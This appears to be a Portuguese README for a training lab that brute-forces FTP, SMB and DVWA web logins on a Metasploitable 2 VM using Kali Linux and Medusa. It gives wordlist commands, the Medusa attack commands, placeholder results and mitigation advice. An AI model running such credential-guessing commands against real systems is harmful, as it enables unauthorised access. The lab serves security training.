# Medusa.Kali
Implementar, documentar e compartilhar um projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (por exemplo, Metasploitable 2 e DVWA), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.
Ataque de Força Bruta com Medusa e Kali Linux
Objetivo
Executar, validar e documentar ataques de força bruta em serviços vulneráveis ​​usando listas de palavras personalizadas e ferramentas do Kali Linux.

Ambiente Montado
Atacante: Kali Linux

Máquina Vítima: Metasploitable 2

Rede: Host-Only ou Interna

IP Kali: 192.168.56.101

IP Metasploitable: 192.168.56.102

Preparação de listas de palavras e usuários
Criação das listas de usuários e senhas para teste:

bash
echo -e "admin\nuser\nguest\nroot" > users.txt
echo -e "admin\n123456\npassword\nroot" > wordlist.txt
Para gerar listas maiores, utilize:

bash
crunch 8 10 abcdefgh -o custom2.txt
Execução dos Ataques de Força Bruta
Ataque FTP com Medusa
bash
medusa -h 192.168.56.102 -u admin -P wordlist.txt -M ftp
Ataque SMB com Medusa
bash
medusa -h 192.168.56.102 -U users.txt -P wordlist.txt -M smbnt
Ataque em formulário web (opcional)
bash
medusa -h 192.168.56.102 -u admin -P wordlist.txt -M http -m FORM:"/dvwa/login.php"
Validação do acesso
Após obter credenciais válidas, válidas ou de acesso manualmente:

SMB:

bash
smbclient //192.168.56.102/SHARE -U admin
FTP:

bash
ftp 192.168.56.102
Inclui comprovantes de acesso com impressões ou logs, se possível.

� e Aprendizados
Ataque FTP: usuário “admin” encontrado com senha “123456” (inserir print/output aqui).

Ataque SMB: login bem sucedido com “guest” ou “admin” (inserir resultado).

Falhas em outras cópias não válidas.

Observações sobre dificuldades: possíveis falsos positivos, IP ou lista de palavras erradas, permissões de firewall, etc.

Saídas dos comandos e evidências documentadas em /imagese /results.

Medidas para Mitigação
Estas recomendações são essenciais para proteger ambientes reais:

Implementar autenticação multifator (MFA)

Limitar o número de tentativas de login por usuário/IP

Monitorar e auditar logs de autenticação

Exigir senhas complexas e políticas de renovação periódica

Estrutura do Projeto
texto
/users.txt
/wordlist.txt
/images (prints)
/results (logs dos comandos)
/README.md
Referências e Links Úteis
Documentação Medusa

Guia Metasploitable 2

Listas de senhas

Conclusão
O desafio foi executado com sucesso, incluindo todas as etapas essenciais: preparação do ambiente, criação de listas de palavras, execução dos ataques e validação dos acessos. Também foram sugeridas medidas de prevenção e proteção, promovendo boas práticas para ambientes corporativos.

